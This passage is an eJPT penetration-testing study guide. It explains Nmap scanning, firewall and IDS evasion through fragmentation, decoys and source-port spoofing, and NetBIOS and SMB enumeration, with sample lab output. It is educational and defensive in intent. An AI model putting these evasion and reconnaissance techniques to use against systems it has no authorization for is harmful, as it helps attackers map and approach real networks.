# eJPT Study Guide: Module 4.2 Network-Based Attacks

Source: INE eJPT course, module "4.2 Host and Network Penetration
Testing: Network-Based Attacks".

Order of blocks follows the order of the course screenshots, pages 1 to 35.
Module 4.1.1 covered Windows host attacks and 4.1.2 covered Linux host
attacks. This module attacks the network between the hosts.

## 1. Module at a Glance

**Module name:** 4.2 Host and Network Penetration Testing: Network-Based
Attacks.

The course lists five topics for this module: Host Discovery and Port
Scanning, Service Enumeration, MITM and Network-Based Attacks, Windows
Exploitation and Post-Exploitation, and Linux Exploitation and
Post-Exploitation. The slide prints the fourth heading as "Exploitation &
Exploitation". That is a typo in the course material, kept here so you
recognise it on screen. It means exploitation and post-exploitation.

**Exam domains fed:**

- Host and Network Penetration Testing (35 percent): this is the module's
  home domain. Every technique here is network discovery, a
  man-in-the-middle attack, or a relay that turns captured traffic into a
  session.
- Host and Network Auditing (25 percent): SMB, NetBIOS, and SNMP are the
  three services you audit for null sessions, weak community strings, and
  missing message signing.
- Assessment Methodologies (25 percent): the order of work is the
  methodology. Discover hosts, scan ports, enumerate services, poison the
  network, relay credentials, pivot, loot.

**What the exam expects from this module:** you find hosts on a subnet,
you read what SMB and SNMP give away without credentials, you turn a
captured or guessed credential into a shell, and you reach a second
network through the first host. The exam does not ask you to recite the
OSI model. It asks you to run the right command against the right port and
read the output correctly.

**The 10 things to remember most:**

1. A SYN scan (`-sS`) asks "is this port open". An ACK scan (`-sA`) asks
   "is a firewall blocking this port". `unfiltered` means not blocked, not
   open.
2. `-Pn` skips host discovery. Use it when ICMP is blocked and the host
   looks down.
3. Fragmentation (`-f`, `--mtu`) and decoys (`-D`) change how the packet
   looks, not what the scan finds.
4. NetBIOS is the old name service on 137, 138, and 139. SMB is the file
   sharing protocol on 445. Modern Windows runs SMB without NetBIOS.
5. `smb-security-mode` tells you three things that matter: the account
   used, whether message signing is on, and whether guest access works.
   Signing off plus guest on is the relay and null session setup.
6. `smb-enum-users` gives you usernames and RIDs. RID 500 is
   Administrator, 501 is Guest, and anything above 1000 is a real account.
7. Hydra against SMB runs one task at a time. SMB does not like parallel
   logins.
8. PsExec turns a local admin credential into SYSTEM. It uploads a service
   binary to `ADMIN$` and starts it.
9. Pivoting has two halves: a route inside Metasploit (`autoroute`) and a
   proxy for tools outside Metasploit (`socks_proxy` plus proxychains).
10. SNMP community strings are passwords. `public`, `private`, and `secret`
    are the defaults people forget to change.

**Skill checklist (I can ...):**

- I can run a ping scan and a fast SYN scan and read the port list.
- I can explain what `unfiltered` means on an ACK scan.
- I can fragment a scan and add decoys, and say why each option exists.
- I can tell NetBIOS ports from SMB ports and say which one carries files.
- I can enumerate SMB dialects, signing, and users with Nmap scripts.
- I can list shares with smbclient and read the error when SMB1 is off.
- I can brute force SMB with Hydra and use a hit with psexec.
- I can add a route with autoroute and start a SOCKS proxy.
- I can run nmap through proxychains and explain why `-sT` is required.
- I can map a remote share with `net use` and read it with `dir`.
- I can explain a null session and test for one.
- I can enumerate SNMP with snmpwalk, snmpget, and the Nmap snmp scripts.
- I can explain an SMB relay attack in four steps.
- I can set up the smb_relay module and the ARP and DNS spoofing it needs.
- I can chain a scan, an SNMP leak, a null session, a credentialed share,
  an SSH tunnel, and a final share into one path.

> **REMEMBER:** Every technique in this guide is for authorized labs and
> legal practice only. Use it on systems you own or have written
> permission to test.

## 2. Big Picture Map

Where this module sits in the pentest flow:

```text
+----------+   +----------+   +------------+
| 1 Find   |-->| 2 Scan   |-->| 3 Enumerate|
|   hosts  |   |   ports  |   |  services  |
+----------+   +----------+   +-----+------+
                                    |
    +-------------------------------+
    |
    v
+----------+   +----------+   +------------+
| 4 Poison |-->| 5 Relay  |-->| 6 Shell    |
|  ARP/DNS |   |  capture |   |  on host   |
+----------+   +----------+   +-----+------+
                                    |
    +-------------------------------+
    |
    v
+----------+   +----------+   +------------+
| 7 Pivot  |-->| 8 Loot   |-->| 9 Report   |
|  route   |   |  flags   |   |            |
+----------+   +----------+   +------------+
```

Steps 1 to 3 are discovery. Steps 4 to 6 are the network attack: you put
yourself between two hosts, capture an authentication, and relay it. Steps
7 to 9 are what you do with the access: reach the next subnet, read the
loot, and write it down.

**The phases in this module's words:**

| Phase | What you do here | Tool |
|-------|------------------|------|
| Discover | Find live hosts on the subnet | nmap -sn |
| Scan | List open TCP and UDP ports | nmap -sS, -sU |
| Enumerate | Read SMB, NetBIOS, SNMP details | NSE scripts, smbclient |
| Poison | Put yourself between two hosts | arpspoof, dnsspoof |
| Capture | Collect NTLM authentication | smb_relay |
| Pivot | Route into the next subnet | autoroute, socks_proxy |
| Loot | Read shares and flags | net use, smbclient |

**Where this module sits in the course.** Module 4.1.1 attacked Windows
hosts: IIS, SMB, RDP, WinRM, UAC, Mimikatz. Module 4.1.2 attacked Linux
hosts: Shellshock, SSH, Samba, kernel exploits, cron, SUID. Both assume
you can already reach the host. This module attacks the path between
hosts, and then uses one host to reach another. That is why it carries the
pivoting material the exam leans on.

**The shape they share:**

1. A service is exposed on the network and answers before authentication.
2. You enumerate it and collect names, versions, and configuration.
3. You get a credential, a hash, or a null session.
4. You use it to log in, relay, or execute a command.
5. You pivot from the first host into the next subnet.
6. You read the shares and record the flags.

## 3. Concept-by-Concept Guide

### 3.1 Network Protocols and Packets

**In one line:** A protocol is the agreed set of rules two hosts use to
talk, and the unit they exchange is a packet.

**Theory in simple words.** A network protocol is a written agreement
about how data is formatted, addressed, sent, and acknowledged. Two
computers from different makers, running different operating systems, can
exchange a file only because both follow the same protocol. The notes make
this point directly: protocols let different hardware and software
communicate.

There are many protocols because there are many jobs. HTTP moves web
pages, FTP moves files, SMB shares folders, DNS turns names into
addresses, SNMP reports device health. Each one has its own rules and its
own default port.

A packet is the unit of data that actually crosses the wire. The notes
describe it as a stream of bits travelling as electrical signals on
Ethernet or radio waves on Wi-Fi, which the receiving card turns back into
zeros and ones. In practice a packet is a small envelope: a header with
addresses and control fields, then a payload.

Analogy: a protocol is a language and a packet is one sentence. Two people
must speak the same language for the sentence to mean anything. The postal
system then moves each sentence in its own envelope, with a from address
and a to address on the front.

**How it works:**

1. An application produces data, for example a file you want to copy.
2. The operating system cuts it into pieces small enough for the network.
3. Each piece gets a header with source and destination addresses.
4. The piece travels as electrical, optical, or radio signals.
5. Each device on the path reads the header and forwards the piece.
6. The receiver reassembles the pieces in order and hands the data up.

**Hands-on: watch packets with tcpdump.**

tcpdump is a command line packet capture tool. It is installed by default
on Kali. You use it because it shows the raw exchange that every other
tool in this module depends on.

> **ADDED CONTEXT:** the notes explain packets in theory but do not show a
> capture command. This one is added so you can see the idea.

```bash
tcpdump -i eth0 -c 5 -n icmp
```

Part by part:

- `tcpdump` is the program.
- `-i eth0` listens on interface eth0. Use `ip a` to find your interface.
- `-c 5` stops after 5 packets.
- `-n` keeps addresses numeric, so no DNS lookups slow the output.
- `icmp` is the filter. It captures only ping traffic.

Sample output:

```text
tcpdump: verbose output suppressed, use -v or -vv for full decode
listening on eth0, link-type EN10MB (Ethernet), capture size 262144
13:02:11.441029 IP 10.10.23.4 > 10.4.27.83: ICMP echo request
13:02:11.449871 IP 10.4.27.83 > 10.10.23.4: ICMP echo reply
```

How to read it:

- The timestamp comes first, then the protocol family `IP`.
- `10.10.23.4 > 10.4.27.83` is source then destination.
- `ICMP echo request` is the ping going out, `echo reply` is the answer.
- Two lines per ping: one out, one back.

**Useful variations:**

- Capture one host: `tcpdump -i eth0 -n host 10.4.27.83`
- Capture one port: `tcpdump -i eth0 -n tcp port 445`
- Write to a file for Wireshark: `tcpdump -i eth0 -w cap.pcap`
- Read it back: `tcpdump -r cap.pcap -n`

**Common mistakes and fixes:**

- Capturing on the wrong interface. Fix: run `ip a` and use the name with
  an IP address on the target subnet.
- Forgetting `-n`, then waiting on DNS. Fix: always add `-n` in a lab.
- Expecting to see other hosts' traffic. Fix: on a switched network you
  only see broadcast, your own traffic, and traffic you have poisoned.
  That is exactly why ARP spoofing exists.

**Worked example.** You run `ping -c 2 10.4.27.83` in one terminal and
`tcpdump -i eth0 -n icmp` in another. You see two echo requests and two
replies. The round trip is about 9 ms. You now know the host is up and
that ICMP is allowed, which means a plain `nmap -sn` will find it.

**Lab question angle:** "Which protocol and port does SMB use?" Answer:
SMB over TCP 445, and over TCP 139 when it runs on NetBIOS. "What is a
packet?" Answer: the unit of data with a header and a payload that carries
one piece of a message.

**Why it works and how defenders stop it:** protocols are open standards,
so anyone can speak them, including an attacker. Defenders cannot hide the
protocol. They restrict which hosts may speak it, with firewall rules,
network segmentation, and authenticated protocols.

**Memory aid:** Protocol is the language, packet is the sentence.

### 3.2 The OSI Model

**In one line:** The OSI model splits network communication into seven
layers so you can say exactly where a tool or a fault lives.

**Theory in simple words.** OSI stands for Open Systems Interconnection.
It is a conceptual framework, not a product. The International
Organization for Standardization (ISO) published it so that different
systems could be described with the same vocabulary. It has seven layers,
each with one job.

The value in a pentest is shorthand. When someone says "layer 2 attack"
they mean ARP spoofing. "Layer 3" means IP addressing and routing. "Layer
4" means TCP and UDP ports. "Layer 7" means the application protocol, such
as SMB or SNMP. Every tool in this module sits at a known layer, and
knowing the layer tells you what the tool can and cannot see.

Analogy: a shipping company. The physical layer is the road, the data link
layer is the truck, the network layer is the address on the parcel, the
transport layer is the tracking number, and the top layers are the letter
inside and the language it is written in.

**How it works:** the seven layers, top to bottom.

| # | Layer | Job | Examples |
|---|-------|-----|----------|
| 7 | Application | Services for the user | HTTP, FTP, SSH, DNS |
| 6 | Presentation | Format, encrypt, compress | SSL/TLS, JPEG, GIF |
| 5 | Session | Start and manage sessions | APIs, NetBIOS, RPC |
| 4 | Transport | End to end, flow control | TCP, UDP |
| 3 | Network | Logical addressing, routing | IP, ICMP, IPSec |
| 2 | Data link | Frames, MAC addresses, errors | Ethernet, PPP |
| 1 | Physical | Cables, radio, signals | USB, fiber, hubs |

The layers that matter most in this module:

- Layer 2 carries frames inside one subnet. ARP lives here, and ARP
  spoofing is the first half of the relay attack in 3.17.
- Layer 3 carries packets between subnets. Routing and pivoting live here.
- Layer 4 carries TCP and UDP segments. Ports and scans live here.
- Layer 7 carries the application protocol. SMB, SNMP, and DNS live here,
  and so does every credential you capture.

**Hands-on: walk the layers on your own machine.**

> **ADDED CONTEXT:** the notes show the table only. These four commands
> let you see one layer at a time.

```bash
ip link show
```

Output:

```text
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel
    link/ether 08:00:27:d4:ee:5d brd ff:ff:ff:ff:ff:ff
```

- Layer 2. `link/ether` is the MAC address. ARP spoofing attacks this.

```bash
ip addr show eth0
```

Output:

```text
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500
    inet 10.10.23.4/24 brd 10.10.23.255 scope global eth0
```

- Layer 3. `inet` is the IP address and the subnet mask.

```bash
ss -tlnp
```

Output:

```text
State  Recv-Q Send-Q Local Address:Port  Process
LISTEN 0      128    0.0.0.0:22          users:(("sshd",pid=812))
```

- Layer 4. A listening TCP port and the process that owns it.

```bash
curl -sI http://demo.ine.local | head -3
```

Output:

```text
HTTP/1.1 200 OK
Server: Apache/2.4.6 (Unix)
```

- Layer 7. The application protocol and its banner.

**Useful variations:** `nmap -sS` is layer 4, `nmap -sn` uses layers 2 and
3, `arpspoof` is layer 2, and `dnsspoof` is layer 7 over UDP.

**Common mistakes and fixes:**

- Treating the model as a strict stack that software must follow. Fix: it
  is a description. Real protocols blur the lines, and TLS sits between 4
  and 7 in practice.
- Confusing layer 2 and layer 3 addresses. Fix: MAC is layer 2 and stays
  inside one subnet. IP is layer 3 and is routed between subnets.
- Saying "port 445 is a layer 7 port". Fix: the port is layer 4, the
  service behind it is layer 7.

**Worked example.** A scan shows 445 open but `smbclient` cannot list
shares. You work down the layers: layer 3 ping works, layer 4
`nc -zv 10.4.30.139 445` connects, layer 7 returns
`NT_STATUS_ACCESS_DENIED`. The fault is authentication, not the network.
The model told you where to look.

**Lab question angle:** "At which OSI layer does ARP spoofing operate?"
Answer: layer 2. "Which layer does a SYN scan probe?" Answer: layer 4.

**Why it works and how defenders stop it:** the model is only a map, so it
cannot be attacked. What it maps can. Defenders use it the same way: a
firewall at layers 3 and 4, an IDS at layer 7, port security at layer 2.

**Memory aid:** Please Do Not Throw Sausage Pizza Away, from layer 1 up:
Physical, Data link, Network, Transport, Session, Presentation,
Application.

### 3.3 Host Discovery and Port Scanning

**In one line:** A ping scan tells you which hosts are alive, and a port
scan tells you which doors on each host are open.

**Theory in simple words.** Host discovery sends a probe that any live
host should answer, usually an ICMP echo request or a TCP packet to a
common port. Port scanning sends a packet to a specific port and reads the
reply. The reply type tells you the port state.

Three states matter:

- `open`: something is listening and accepted the connection.
- `closed`: the host is alive but nothing is listening. A closed TCP port
  answers with RST.
- `filtered`: no reply, or an ICMP error. A firewall or filter dropped the
  packet.

The notes add a fourth word, `unfiltered`, which only appears on an ACK
scan. It means the packet was not blocked. It says nothing about whether a
service is listening.

Analogy: a building. Host discovery asks whether anyone is inside. A port
scan knocks on each door. Open means someone answered. Closed means the
door exists but the room is empty. Filtered means a guard stopped you
before you reached the door.

**How it works:**

1. Nmap sends a discovery probe, or skips it with `-Pn`.
2. For each port in the scan list, Nmap sends a SYN packet.
3. An open port answers SYN-ACK. Nmap sends RST to close it politely.
4. A closed port answers RST.
5. No answer, or an ICMP unreachable, marks the port filtered.
6. Nmap prints the state and, with `-sV`, the service and version.

**Hands-on: nmap.**

Nmap is the standard port scanner. The notes use version 7.91. You use it
because it is fast, scriptable, and every lab and exam expects it.

Command 1, host discovery:

```bash
nmap -sn 10.4.27.83
```

Part by part:

- `-sn` means scan without ports. It only checks whether the host is up.
  Older material writes `-sP`, which does the same thing.
- `10.4.27.83` is the target.

Output:

```text
Starting Nmap 7.91 ( https://nmap.org ) at 2023-11-29 00:32
Nmap scan report for 10.4.27.83
Host is up (0.0099s latency).
Nmap done: 1 IP address (1 host up) scanned in 0.10 seconds
```

Command 2, fast SYN scan:

```bash
nmap -Pn -sS -F 10.4.27.83
```

Part by part:

- `-Pn` skips host discovery and treats the host as up. The notes show the
  warning line it prints.
- `-sS` is a TCP SYN scan, also called a half-open scan. It never finishes
  the handshake, so it is quieter and faster.
- `-F` means fast: scan the 100 most common ports instead of the top 1000.

Output (the warning line is wrapped here for width):

```text
Host discovery disabled (-Pn). All addresses will be marked 'up' and
scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2023-11-29 00:32 IST
Nmap scan report for 10.4.27.83
Host is up (0.0096s latency).
Not shown: 92 closed ports
PORT     STATE SERVICE
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
3389/tcp open  ms-wbt-server
49152/tcp open unknown
49153/tcp open unknown
49154/tcp open unknown
49155/tcp open unknown
```

How to read it:

- `Not shown: 92 closed ports` plus 8 open ports is the 100 ports of `-F`.
- 135 is RPC, 139 is NetBIOS session, 445 is SMB, 3389 is RDP. This is a
  Windows host.
- 49152 to 49155 are dynamic RPC ports. Windows opens them for services
  that use RPC. They are normal on a Windows server.
- The scan took 0.18 seconds. A fast scan on a local subnet is normal.

Command 3, ACK scan:

```bash
nmap -Pn -sA -p445,3389 10.4.27.83
```

- `-sA` sends an ACK packet instead of a SYN.
- `-p445,3389` limits the scan to two ports.

Output:

```text
PORT     STATE      SERVICE
445/tcp  unfiltered microsoft-ds
3389/tcp unfiltered ms-wbt-server
```

How to read it: `unfiltered` means a stateful firewall did not drop the
ACK. It does not mean the port is open. To prove open, use `-sS` or `-sT`.

Command 4, version detection:

```bash
nmap -Pn -sS -sV -F 10.4.27.83
```

The notes capture ends before the results. The command is still worth
knowing: `-sV` probes each open port and prints the service and version.

**Useful variations:**

- All 65535 TCP ports: `nmap -Pn -p- 10.4.27.83`
- UDP top ports: `nmap -sU --top-ports 20 10.4.27.83`
- Default scripts and versions: `nmap -sS -sV -sC 10.4.27.83`
- No ping and no DNS: `nmap -Pn -n -sS 10.4.27.83`

**Common mistakes and fixes:**

- Reading `unfiltered` as open. Fix: run a SYN scan on the same port.
- Forgetting `-Pn` on a host that blocks ICMP. Fix: the host shows as down
  and the scan stops. Add `-Pn`.
- Using `-sS` without root. Fix: raw sockets need root. Run with `sudo` or
  use `-sT`, which uses a full connect.
- Scanning a whole /16 with `-p-`. Fix: it takes hours. Scan the live hosts
  from `-sn` first, and use `-F` or a port list.

**Worked example.** You are given 10.4.27.0/24. `nmap -sn 10.4.27.0/24`
returns three hosts. You run `nmap -Pn -sS -sV -F` on each. One shows 445
and 3389 open with `Microsoft Windows Server 2008 R2 - 2012`. That host
becomes the SMB target for the rest of the lab.

**Lab question angle:** "How many TCP ports are open on the target?"
Answer: count the rows in the STATE column marked open. "What service runs
on 3389?" Answer: RDP, `ms-wbt-server`.

**Why it works and how defenders stop it:** a scanner is just a client
that asks. Defenders cannot stop the question, so they limit the answer:
firewall rules, port knocking, rate limiting, and IDS signatures for scan
patterns.

**Memory aid:** `-sn` finds the house, `-sS` knocks on the doors, `-sA`
checks whether a guard is standing in front of them.

### 3.4 Fragmentation, MTU, and Decoys

**In one line:** Fragmentation splits a scan packet into small pieces, and
decoys hide the real source among fake ones.

**Theory in simple words.** Every network link has a maximum packet size,
called the MTU, for Maximum Transmission Unit. Ethernet's default is 1500
bytes. If a packet is larger, IP splits it into fragments and the receiver
reassembles them. The fragments carry an offset so they can be put back in
order.

Some firewalls and intrusion detection systems inspect only the first
fragment, or fail to reassemble fragments correctly. An attacker can use
that gap: split the scan packet so the interesting part lands in a later
fragment. Nmap's `-f` option does this with 8-byte fragments. `--mtu` lets
you set the fragment size yourself.

A decoy scan sends the same probe from several fake source addresses at
the same time as the real one. The defender sees many sources and cannot
tell which one is real.

Analogy: fragmentation is mailing a letter one word per envelope. A guard
who only reads the first envelope learns nothing. Decoys are a crowd
walking through the gate at once, so the guard cannot follow one person.

**How it works:**

1. Nmap builds the probe packet.
2. With `-f`, it splits the packet into 8-byte fragments.
3. With `--mtu N`, it splits at N bytes. N must be a multiple of 8.
4. Each fragment gets its own IP header and an offset.
5. The target reassembles them before the TCP layer sees the packet.
6. With `-D`, Nmap sends the same probe from each decoy address and from
   the real address.

**Hands-on: fragmented scan.**

```bash
nmap -Pn -sS -sV -p80,445,3389 -f 10.4.27.83
```

Part by part:

- `-f` fragments the packets into 8-byte pieces.
- `-p80,445,3389` keeps the scan small so the capture is readable.

Output:

```text
PORT     STATE  SERVICE      VERSION
80/tcp   closed http
445/tcp  open   microsoft-ds Microsoft Windows Server 2008 R2 - 2012
3389/tcp open   ssl/ms-wbt-server?
Service Info: OS: Windows Server 2008 R2 - 2012
```

How to read it: the result is the same as an unfragmented scan. That is
the point. Fragmentation changes the shape of the traffic, not the truth
of the port state.

The Wireshark capture from the notes shows the fragments:

```text
IPv4  42  Fragmented IP protocol (proto=TCP 6, off=0, ID=0b20)
IPv4  42  Fragmented IP protocol (proto=TCP 6, off=8, ID=0b20)
TCP      4250185 > 80 [SYN] Seq=0 Win=1024 Len=0 MSS=1460
```

- Two 42-byte fragments, then the reassembled TCP segment.
- `off=0` and `off=8` are the fragment offsets.
- `[Reassembled in frame: 20]` in the packet detail tells you Wireshark
  rebuilt the packet in frame 20.
- `Data (8 bytes)` shows the payload that was split.

Command 2, custom MTU:

```bash
nmap -Pn -sS -sV -p80,445,3389 -f --mtu 8 10.4.27.83
```

`--mtu 8` sets an 8-byte fragment size. The notes capture ends before the
results. `-f` and `--mtu` do the same job; do not use both at once.

Command 3, decoys and padding:

```bash
nmap -Pn -sS -sV -p445,3389 -f --data-length 200 \
  -D 10.10.23.1,10.10.23.2 10.4.27.83
```

- `--data-length 200` adds 200 random bytes to each packet, so the packet
  size does not match a known scanner signature.
- `-D` lists decoy source addresses. Nmap adds your real address to the
  list automatically.

Output:

```text
PORT     STATE SERVICE      VERSION
445/tcp  open  microsoft-ds Microsoft Windows Server 2008 R2 - 2012
3389/tcp open  ssl/ms-wbt-server?
```

Command 4, spoofed source port:

```bash
nmap -Pn -sS -sV -p445,3389 -f --data-length 200 -g 53 \
  -D 10.10.23.1,10.10.23.2 10.4.27.83
```

`-g 53` sets the source port to 53, the DNS port. A firewall that allows
DNS out will let the packet through. The notes capture ends before the
results.

**Useful variations:**

- Bigger fragments: `--mtu 16` or `--mtu 32`.
- More decoys: `-D RND:10` picks 10 random addresses.
- Random data on every packet: `--data-length 50`.

**Common mistakes and fixes:**

- Using `-f` and `--mtu` together. Fix: pick one. Nmap warns and ignores
  one of them.
- Setting `--mtu` to a number that is not a multiple of 8. Fix: use 8, 16,
  24, 32.
- Expecting decoys to hide you completely. Fix: decoys do not work on a
  local subnet where the switch learns real MAC addresses, and modern
  firewalls reassemble fragments. Treat both as exam knowledge, not a
  guarantee.
- Forgetting that `-D` needs a working route to the decoy addresses. Fix:
  use addresses in the same subnet as the target.

**Worked example.** A lab firewall blocks a plain SYN to 445 but allows
DNS. You run the `-g 53` command and the port answers. You record the
finding as "egress filter allows port 53 only". That is a firewall rule
you can report, not just a port.

**Lab question angle:** "Which Nmap option fragments packets?" Answer:
`-f`, or `--mtu` with a size. "What does `-D` do?" Answer: it sends the
probe from decoy addresses to confuse source-based detection.

**Why it works and how defenders stop it:** old firewalls inspected only
the first fragment. Modern ones reassemble before inspection, and IDS
engines track fragment overlap. Defenders also baseline normal packet
sizes, so `--data-length` stands out.

**Memory aid:** `-f` fragments, `-D` decoys, `-g` gives a fake source
port.

### 3.5 NetBIOS and SMB

**In one line:** NetBIOS is the old Windows name service, and SMB is the
file sharing protocol that modern Windows runs without it.

**Theory in simple words.** The notes are careful about this: NetBIOS and
SMB are two different technologies that grew up together.

NetBIOS stands for Network Basic Input/Output System. It is an API and a
set of protocols that let applications on different computers find each
other on a local network. It has three services:

- Name service on UDP 137: register, release, and resolve names.
- Datagram service on UDP 138: connectionless messages and broadcasts.
- Session service on TCP 139: connection-oriented data transfer.

SMB stands for Server Message Block. It is the protocol that shares files,
printers, and named pipes. It lets you open a file on a remote computer as
if it were local. It has four generations:

- SMB 1.0: original, used by Windows XP and older. It has serious flaws.
- SMB 2.0 and 2.1: Windows Vista and Server 2008. Faster, safer.
- SMB 3.0 and later: Windows 8 and Server 2012. Adds encryption and
  multichannel.

SMB uses TCP 445 directly. It uses TCP 139 only when it runs over NetBIOS.
Modern Windows can run SMB with NetBIOS disabled, and uses DNS for name
resolution instead.

Analogy: NetBIOS is the old switchboard that tells you which desk belongs
to whom. SMB is the courier who actually carries the folders between
desks. The building can keep the courier and throw out the switchboard.

**How it works:**

1. A client wants a file on a server.
2. It resolves the server name, by DNS or by NetBIOS name service.
3. It opens a TCP connection to 445, or to 139 for NetBIOS sessions.
4. Client and server negotiate an SMB dialect.
5. The client authenticates, as guest, as a local user, or as a domain
   user.
6. The client opens a share and reads or writes files.

**Hands-on: see both services on one host.**

```bash
nmap -Pn -sS -sV -p139,445 target1.ine.local
```

Part by part:

- `-p139,445` scans the NetBIOS session port and the SMB port together.
- `-sV` asks each open port what it is.

Output:

```text
PORT    STATE SERVICE      VERSION
139/tcp open  netbios-ssn  Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn  Samba smbd 4.19.5-Ubuntu
```

How to read it:

- Both ports report `netbios-ssn` because that is the service name Nmap
  knows for SMB traffic.
- The version string tells you the implementation. `Samba` means Linux.
  `Microsoft Windows` means Windows.
- If 139 is open and 445 is closed, the host is running SMB over NetBIOS
  only. That is an old or hardened configuration.

**Useful variations:**

- NetBIOS name service only: `nmap -sU -p137 10.4.30.139`
- SMB dialects: `nmap -p445 --script smb-protocols 10.4.30.139`
- SMB operating system: `nmap -p445 --script smb-os-discovery 10.4.30.139`

**Common mistakes and fixes:**

- Assuming 139 and 445 are the same service. Fix: same protocol family,
  different transport. 445 is direct, 139 is over NetBIOS.
- Assuming SMB means Windows. Fix: Samba is SMB on Linux, and it is
  everywhere.
- Blocking 139 and thinking SMB is closed. Fix: check 445.

**Worked example.** A scan shows 139 open with `Samba smbd 3.X - 4.X` and
445 open with `Samba smbd 4.19.5-Ubuntu`. You write down "Linux file
server, SMB1 likely enabled". The next step is `smb-protocols` to confirm
the dialects.

**Lab question angle:** "Which ports does NetBIOS use?" Answer: 137 UDP
for names, 138 UDP for datagrams, 139 TCP for sessions. "Which port does
SMB use directly?" Answer: 445 TCP.

**Why it works and how defenders stop it:** SMB is designed to share, so
it answers. Defenders disable SMB1, require signing, block 139 and 445 at
the perimeter, and segment file servers away from user networks.

**Memory aid:** 137 names, 138 datagrams, 139 sessions, 445 files.

### 3.6 SMB Enumeration with Nmap Scripts

**In one line:** Nmap's SMB scripts read the dialect list, the security
settings, and the user list from port 445 without logging in.

**Theory in simple words.** NSE stands for Nmap Scripting Engine. A script
is a small Lua program that runs after the port scan and talks to the
service. The `smb-*` scripts are the ones you use on 445. They cover
dialects, security mode, users, shares, and sessions.

The notes run five tools in a row on the same host: `nbtscan`,
`nmblookup`, `nbstat.nse`, `smb-protocols`, and `smb-security-mode`. Each
answers a different question. The first two ask the NetBIOS name service.
The last two ask SMB directly.

Analogy: you are at a hotel front desk. `nbtscan` asks every room "what is
your name". `smb-protocols` asks the desk "which languages do you speak".
`smb-security-mode` asks "do you check ID at the door". `smb-enum-users`
asks "who is staying here".

**How it works:**

1. Nmap connects to 445 and negotiates an SMB dialect.
2. The script sends a specific request, such as a negotiate, a session
   setup, or an enumeration call.
3. The server answers with its configuration or its user list.
4. Nmap prints the answer under `Host script results`.
5. No credentials are needed for the negotiate and security mode calls.
   User enumeration depends on the server allowing anonymous RPC.

**Hands-on: the scan and the name lookups.**

Command 1, full port scan of the demo host:

```bash
nmap demo.ine.local
```

Output:

```text
Nmap scan report for demo.ine.local (10.4.30.139)
Host is up (0.0096s latency).
Not shown: 990 closed tcp ports (reset)
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
49152/tcp open  unknown
49153/tcp open  unknown
49154/tcp open  unknown
49155/tcp open  unknown
49160/tcp open  unknown
49161/tcp open  unknown
```

How to read it: 990 closed plus 10 open is the default 1000 ports. The
49152 to 49161 range is the dynamic RPC range. A Windows host with RPC,
NetBIOS, SMB, and RDP open is a classic Windows target.

Command 2, NetBIOS name scan:

```bash
nbtscan 10.10.4.0/24
```

Output:

```text
Doing NBT name scan for addresses from 10.10.4.0/24
IP address       NetBIOS Name     Server    User     MAC address
------------------------------------------------------------------
10.10.4.0        Sendto failed: Permission denied
10.10.4.255      Sendto failed: Permission denied
```

- `nbtscan` sends a NetBIOS status query to every address in the range.
- `Sendto failed: Permission denied` means the local firewall or the
  container blocked the broadcast. It is a local problem, not a target
  problem.
- The `/24` and `/20` scans on 10.4.30.0 returned no rows. The notes show
  them as empty, so do not invent results.

Command 3, name lookup for one host:

```bash
nmblookup -A 10.4.30.139
```

Output:

```text
Looking up status of 10.4.30.139
No reply from 10.4.30.139
```

- `-A` asks for the NetBIOS names registered by one IP address.
- `No reply` means the host does not answer NetBIOS name queries. Modern
  Windows can have NetBIOS over TCP/IP disabled, which is exactly what the
  theory in 3.5 describes.

Command 4, UDP check:

```bash
nmap -sU -p 137 10.4.30.139
```

Output:

```text
PORT      STATE         SERVICE
137/udp   open|filtered netbios-ns
```

- `open|filtered` means Nmap got no answer. It cannot tell an open UDP
  port from a filtered one without a reply.
- This matches `nmblookup`: the service is not answering.

Command 5, the nbstat script:

```bash
nmap -sU -sV -T4 --script nbstat.nse -p137 -Pn -n 10.4.30.139
```

- `-sU` scans UDP, `-T4` sets an aggressive timing template,
  `--script nbstat.nse` runs the name table script, `-n` skips DNS.
- The notes capture ends before the results. The script would print the
  NetBIOS name table, the workgroup, and the logged-on user if the host
  answered.

Command 6, dialects:

```bash
nmap -p445 --script smb-protocols demo.ine.local
```

Output:

```text
| smb-protocols:
|   dialects:
|     NT LM 0.12 (SMBv1) [dangerous, but default]
|     2.0.2
|     2.1
|     3.0
|     3.0.2
```

How to read it:

- The host speaks SMB1 through SMB 3.0.2.
- `[dangerous, but default]` is Nmap's own warning. SMB1 has known remote
  code execution flaws, including EternalBlue.
- A host that offers SMB1 is a candidate for SMB relay and for SMB1
  exploits.

Command 7, security mode:

```bash
nmap -p445 --script smb-security-mode demo.ine.local
```

Output:

```text
| smb-security-mode:
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
```

How to read it, field by field:

- `account_used: guest` means the script connected as the guest account.
  Guest access works.
- `authentication_level: user` means the server accepts user-level
  authentication, not share-level.
- `challenge_response: supported` means NTLM challenge-response is
  allowed. That is what a relay attack forwards.
- `message_signing: disabled` is the important one. With signing off, a
  relayed authentication is accepted because nothing proves the client
  really sent it. Signing on would break the relay.

Command 8, list shares:

```bash
smbclient -L demo.ine.local
```

Output (the error line is wrapped here for width):

```text
Enter WORKGROUP\root's password:

    Sharename       Type      Comment
    ---------       ----      -------
    ADMIN$          Disk      Remote Admin
    C$              Disk      Default share
    Documents       Disk
    Downloads       Disk
    IPC$            IPC       Remote IPC
    print$          Disk      Printer Drivers
    Public          Disk
Reconnecting with SMB1 for workgroup listing.
do_connect: Connection to demo.ine.local failed
(Error NT_STATUS_RESOURCE_NAME_NOT_FOUND)
Unable to connect with SMB1 -- no workgroup available
```

How to read it:

- `-L` lists shares. It does not connect to one.
- An empty password worked, because the server allows guest listing.
- `ADMIN$` and `C$` are administrative shares. `IPC$` is the pipe share
  used for RPC. `print$` holds printer drivers.
